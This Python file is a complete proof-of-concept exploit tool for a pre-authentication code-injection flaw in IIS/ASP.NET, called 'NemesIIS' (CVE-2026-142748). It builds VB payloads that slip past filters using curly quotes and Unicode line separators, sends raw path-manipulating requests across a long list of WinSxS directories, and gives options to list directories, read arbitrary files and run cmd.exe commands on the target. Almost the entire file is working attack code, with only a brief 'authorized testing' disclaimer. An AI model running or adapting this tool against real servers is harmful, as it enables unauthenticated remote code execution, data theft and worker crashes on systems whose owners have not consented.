#!/usr/bin/env python3
"""
nemesiis_tool.py - CVE-2026-142748 (NemesIIS) proof-of-concept.

Pre-authentication code injection in Microsoft IIS / ASP.NET Framework. A
cookieless "(X(A))" segment plus legacy path normalization reaches a stock VB
default.aspx under \\Windows\\WinSxS\\...aspnet_webadmin...; the request path is
written unescaped into that page's #ExternalSource line pragma, so we close the
pragma and inject VB that runs in the page type's static constructor
(Shared Sub New) before the path error is raised.

Because the whole payload is one URL path segment, it is bounded by the IIS
UrlSegmentMaxLength limit (default 260 bytes); the actions below all use short,
in-process .NET calls to stay under it.

FOR AUTHORIZED SECURITY TESTING ONLY. Each action executes code on the target,
and exploitation attempts can crash the IIS worker (availability impact).

Usage:
    python3 nemesiis_tool.py https://target --detect          # confirm exposure
    python3 nemesiis_tool.py https://target --whoami           # prove code execution
    python3 nemesiis_tool.py https://target --path c:/inetpub/wwwroot
    python3 nemesiis_tool.py https://target --read c:/windows/win.ini
    python3 nemesiis_tool.py https://target --probe            # measure segment limit
    python3 nemesiis_tool.py https://target --proxy http://127.0.0.1:8080 -v
"""

import argparse
import socket
import ssl
import sys
from urllib.parse import urlsplit

# Filter bypasses required to keep the injected VB valid:
#   * ASCII double-quotes are banned, so string literals use curly quotes.
#   * newlines are U+2028 (line separator), not CR/LF.
LS = "\u2028"   # line separator   -> %E2%80%A8
OQ = "\u201c"   # left curly quote  -> %E2%80%9C  (opens a VB string literal)
CQ = "\u201d"   # right curly quote -> %E2%80%9D  (closes it)

MARKER_HEADER = "X-Marker"


def vb_string(text):
    """Return a VB string literal delimited by curly quotes."""
    return OQ + text + CQ


def wrap(body):
    """
    Wrap payload statements in the scaffolding that closes the #ExternalSource
    pragma, opens a static constructor, and comments out the rest of the URL.
    Statements are joined with U+2028 line separators.
    """
    return LS.join(
        [":" + CQ + ",1)", "#If P=0", "End Sub", "Shared Sub New"]
        + body
        + ["r.End", "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'"]
    )


def _preamble(marker):
    """The two statements every payload starts with: grab Response, set marker."""
    return [
        "Dim r=HttpContext.Current.Response",
        "r.AppendHeader(" + vb_string(MARKER_HEADER) + "," + vb_string(marker) + ")",
    ]


def build_code_detect(marker):
    """Detection only: set the marker header and nothing else (shortest payload)."""
    return wrap(_preamble(marker))


def build_code_echo(text, marker):
    """Write an arbitrary string to the response body (proves response control)."""
    return wrap(_preamble(marker) + ["r.Write(" + vb_string(text) + ")"])


def build_code_whoami(marker):
    """Write the worker's current directory (filesystem-independent RCE proof)."""
    return wrap(_preamble(marker) + ["r.Write(System.IO.Directory.GetCurrentDirectory())"])


def build_code(path, marker):
    """List a directory via System.IO.Directory, entries joined by '|'."""
    # System.IO is fully qualified: it is not in the default ASP.NET page
    # <namespaces>, so a bare "IO.Directory" would fail to compile.
    return wrap(_preamble(marker) + [
        "r.Write(String.Join(" + vb_string("|")
        + ",System.IO.Directory.GetFileSystemEntries(" + vb_string(path) + ")))",
    ])


def build_code_read(path, marker):
    """Read a file via System.IO.File.ReadAllText and write its contents."""
    # Relative paths resolve against the worker's cwd (usually
    # C:\\Windows\\System32\\inetsrv), so prefer an absolute path.
    return wrap(_preamble(marker) + [
        "r.Write(System.IO.File.ReadAllText(" + vb_string(path) + "))",
    ])


def build_code_cmd(command, marker):
    """Run 'cmd.exe /c <command>' and write its stdout to the response body."""
    # ~330 chars: exceeds the default 260-byte segment limit; use --probe first.
    return wrap(_preamble(marker) + [
        "Dim i=New Diagnostics.ProcessStartInfo("
        + vb_string("cmd") + "," + vb_string("/c " + command) + ")",
        "i.UseShellExecute=False",
        "i.RedirectStandardOutput=True",
        "r.Write(Diagnostics.Process.Start(i).StandardOutput.ReadToEnd)",
    ])


def encode_path(raw_path):
    """
    Percent-encode only the sequences nuclei encodes (space, '#', U+2028, the two
    curly quotes) and leave everything else literal. Standard urllib quoting must
    not be used: '/', '\\', '.', '(', ')', ',', "'" and '?' must reach the server
    verbatim. '#' is encoded because a literal '#' is the URL fragment delimiter
    and would truncate the request.
    """
    return (raw_path
            .replace(" ", "%20")
            .replace("#", "%23")
            .replace(LS, "%E2%80%A8")
            .replace(OQ, "%E2%80%9C")
            .replace(CQ, "%E2%80%9D"))


def build_request_path(winsxs_dir, code):
    """Assemble the full request target for one WinSxS directory."""
    tail = ("/.../.../.../.../.../.../.../.../Windows/WinSxS/"
            + winsxs_dir
            + "/default.aspx/"
            + "s" * 42
            + "/..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x")
    return encode_path("/(X(A))/" + code + tail)


# WinSxS directories holding the stock default.aspx, per architecture and
# .NET Framework build. The target must have the matching build installed, so
# the tool tries each until one responds (source: nuclei-templates PR #18372).
WINSXS_DIRS = [
    # .NET Framework 4.x
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    # In-box .NET Framework on Server 2019 / 2016 / 2025
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    # .NET Framework 2.0 / 3.5 (keyed by OS build)
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
    # Offline installers, modern Windows (4.6.2 - 4.8.1)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    # Offline installers, Windows 8.1 / Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    # Offline installers, Windows 8 / Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    # ARM64, Windows 11 on ARM
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
]


def component(winsxs_dir):
    """Short label for a WinSxS directory, e.g. 'amd64 4.0.15806.0'."""
    parts = winsxs_dir.split("_")
    if len(parts) >= 5:
        return parts[0] + " " + parts[4]
    return winsxs_dir


def open_socket(scheme, host, port, timeout, insecure, proxy):
    """Connect to (host, port), tunnelling through an HTTP proxy via CONNECT."""
    if proxy:
        pu = urlsplit(proxy)
        if pu.scheme not in ("http", ""):
            raise ValueError("only http:// proxies are supported")
        sock = socket.create_connection((pu.hostname, pu.port or 8080), timeout=timeout)
        sock.sendall((f"CONNECT {host}:{port} HTTP/1.1\r\n"
                      f"Host: {host}:{port}\r\n\r\n").encode("ascii"))
        resp = b""
        while b"\r\n\r\n" not in resp:
            chunk = sock.recv(4096)
            if not chunk:
                break
            resp += chunk
        status_line = resp.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        if " 200 " not in status_line:
            sock.close()
            raise ConnectionError(f"proxy CONNECT failed: {status_line!r}")
    else:
        sock = socket.create_connection((host, port), timeout=timeout)

    if scheme == "https":
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    return sock


def send_raw(scheme, host, port, path, timeout, insecure, proxy=None):
    """
    Send one raw GET and return (status, headers, body).

    Raw sockets are used, not requests/urllib, because those libraries normalize
    the URL (collapsing dot-segments and re-encoding characters) and would
    destroy the hand-crafted request path the exploit depends on.
    """
    request = (f"GET {path} HTTP/1.1\r\n"
               f"Host: {host}\r\n"
               f"Connection: close\r\n\r\n").encode("utf-8")
    sock = open_socket(scheme, host, port, timeout, insecure, proxy)
    try:
        sock.sendall(request)
        chunks = []
        while True:
            data = sock.recv(65536)
            if not data:
                break
            chunks.append(data)
    finally:
        sock.close()

    raw = b"".join(chunks)
    head, _, body = raw.partition(b"\r\n\r\n")
    status_line, *header_lines = head.decode("latin-1").split("\r\n")
    try:
        status = int(status_line.split(" ", 2)[1])
    except (IndexError, ValueError):
        status = -1
    headers = {}
    for line in header_lines:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return status, headers, body.decode("utf-8", "replace")


def is_hit(status, headers, marker):
    """A hit is a 200 that carries our marker header back."""
    return status == 200 and headers.get("x-marker") == marker


def probe_limit(scheme, host, port, args, insecure):
    """
    Binary-search the largest code segment the host accepts. Padded echo payloads
    are used because they cannot fail at compile or runtime, so a miss means the
    request was rejected for length.
    """
    base = len(build_code_echo("", args.marker))

    def hits(dir_, target_len):
        code = build_code_echo("A" * max(0, target_len - base), args.marker)
        req = build_request_path(dir_, code)
        try:
            st, hd, _ = send_raw(scheme, host, port, req, args.timeout, insecure, args.proxy)
        except Exception as exc:
            print(f"[!] probe at {len(code)}: {exc}")
            return False, None
        return is_hit(st, hd, args.marker), st

    dirs = [args.dir] if args.dir else WINSXS_DIRS
    workdir = next((d for d in dirs if hits(d, base)[0]), None)
    if workdir is None:
        print("No directory answered the minimal echo payload: host not vulnerable "
              "here, or no listed WinSxS version matches.")
        return 1
    print(f"[*] probing on component {component(workdir)}; minimal segment {base} accepted.")

    lo, hi, best = base, 400, base
    while lo <= hi:
        mid = (lo + hi) // 2
        ok, st = hits(workdir, mid)
        print(f"    segment {mid}: {'accepted' if ok else f'rejected (status {st})'}")
        if ok:
            best, lo = mid, mid + 1
        else:
            hi = mid - 1

    print(f"\n[=] largest accepted code segment on {host}: {best} chars")
    print(f"    whoami needs {len(build_code_whoami(args.marker))}, "
          f"listing c:/ needs {len(build_code('c:/', args.marker))}.")
    print(f"    Re-run with  --max-segment {best}  to size payloads to this host.")
    return 0


def select_payload(args):
    """Translate the chosen action flag into (code, description)."""
    def no_quotes(value, flag):
        if any(q in value for q in ('"', OQ, CQ)):
            sys.exit(f"[!] {flag} must not contain quotes (the payload has no escaping)")

    if args.detect:
        return build_code_detect(args.marker), "detection (marker header only)"
    if args.echo is not None:
        no_quotes(args.echo, "--echo")
        return build_code_echo(args.echo, args.marker), f"echo {args.echo!r}"
    if args.read is not None:
        no_quotes(args.read, "--read")
        return build_code_read(args.read, args.marker), f"read {args.read}"
    if args.cmd is not None:
        no_quotes(args.cmd, "--cmd")
        return build_code_cmd(args.cmd, args.marker), f"cmd /c {args.cmd}"
    if args.whoami:
        return build_code_whoami(args.marker), "identity (current directory)"
    return build_code(args.path, args.marker), f"listing of {args.path}"


def report_hit(args, host, ver, what, body):
    """Print the result of a successful hit according to the chosen action."""
    if args.detect:
        print(f"\n[+] VULNERABLE: {host} is exploitable via component {ver}.\n"
              f"    An unauthenticated request executed injected .NET code\n"
              f"    (the {MARKER_HEADER} header was returned). No data was read.")
        return

    print(f"\n=== {what} on {host} (component {ver}) ===\n")
    out = body.strip()
    if args.whoami or args.echo is not None or args.cmd is not None or args.read is not None:
        print(out or "(empty body - the action threw or returned nothing)")
    elif out:
        print("\n".join(out.split("|")))
    else:
        print("(empty body - the code ran and returned 200 with the marker, but the\n"
              " listing was empty: either an empty directory, or the app-pool identity\n"
              " cannot read this path. Try a --path the application can read.)")


MISS_HELP = """
No directory produced a hit. Likely causes (run with -v to tell them apart):
  404.14          code segment too long for this host's UrlSegmentMaxLength
  500             VB compile/runtime error in the injected code
  400 / 404.11    request filtering (double-escaping, the '..' sequences)
  200, no marker  header stripped by a proxy/WAF in front of the site
  reset/timeout   WAF dropped the request
Otherwise: patched, a WinSxS version not in the list, or hosted off the Windows drive.
""".rstrip()


def parse_args():
    ap = argparse.ArgumentParser(description="CVE-2026-142748 (NemesIIS) proof-of-concept")
    ap.add_argument("target", help="base URL, e.g. https://host:443")
    ap.add_argument("--path", default="c:/", help="directory to list (default: c:/)")
    ap.add_argument("--detect", action="store_true",
                    help="detection only: shortest marker-header payload, no data read")
    ap.add_argument("--whoami", action="store_true",
                    help="return the worker's identity/cwd (code-execution proof)")
    ap.add_argument("--echo", metavar="TEXT",
                    help="write TEXT to the response body (no quotes)")
    ap.add_argument("--read", metavar="FILE",
                    help="read a file (use '/' not '\\\\'; prefer an absolute path)")
    ap.add_argument("--cmd", metavar="COMMAND",
                    help="run 'cmd.exe /c COMMAND' and capture stdout "
                         "(~330 chars; exceeds the 260 default - check with --probe)")
    ap.add_argument("--probe", action="store_true",
                    help="measure the host's largest accepted code segment")
    ap.add_argument("--marker", default="NEMESIISpoc1", help="marker header value")
    ap.add_argument("--max-segment", type=int, default=260,
                    help="refuse a code segment longer than this (IIS default 260)")
    ap.add_argument("--dir", help="try only this one WinSxS directory")
    ap.add_argument("--proxy", help="HTTP proxy, e.g. http://127.0.0.1:8080")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    ap.add_argument("--timeout", type=float, default=10.0, help="socket timeout (seconds)")
    ap.add_argument("-v", "--verbose", action="store_true",
                    help="print status and a body snippet for every attempt")
    return ap.parse_args()


def main():
    args = parse_args()

    u = urlsplit(args.target)
    scheme = u.scheme or "http"
    host = u.hostname
    if not host:
        sys.exit("could not parse a host from the target URL")
    port = u.port or (443 if scheme == "https" else 80)
    insecure = args.insecure or bool(args.proxy)

    if args.probe:
        return probe_limit(scheme, host, port, args, insecure)

    code, what = select_payload(args)
    seg = len(code)
    if seg > args.max_segment:
        sys.exit(f"[!] injected code is {seg} chars, over the {args.max_segment}-byte "
                 f"URL-segment limit by {seg - args.max_segment}. IIS would reject it "
                 f"with 404.14 before the code runs. Use a shorter action.")
    if args.verbose:
        print(f"[*] code segment: {seg}/{args.max_segment} chars  ({what})")

    for d in [args.dir] if args.dir else WINSXS_DIRS:
        ver = component(d)
        try:
            status, headers, body = send_raw(scheme, host, port,
                                             build_request_path(d, code),
                                             args.timeout, insecure, args.proxy)
        except Exception as exc:
            print(f"[!] {ver}: {exc}")
            continue

        hit = is_hit(status, headers, args.marker)
        print(f"{'[+] HIT ' if hit else '[-]     '}{ver}: "
              f"status={status} x-marker={headers.get('x-marker')!r}")
        if args.verbose:
            print(f"        body[:300]: {body.strip().replace(chr(10), ' ')[:300]!r}")

        if hit:
            report_hit(args, host, ver, what, body)
            return 0

    print(MISS_HELP)
    return 1


if __name__ == "__main__":
    sys.exit(main())
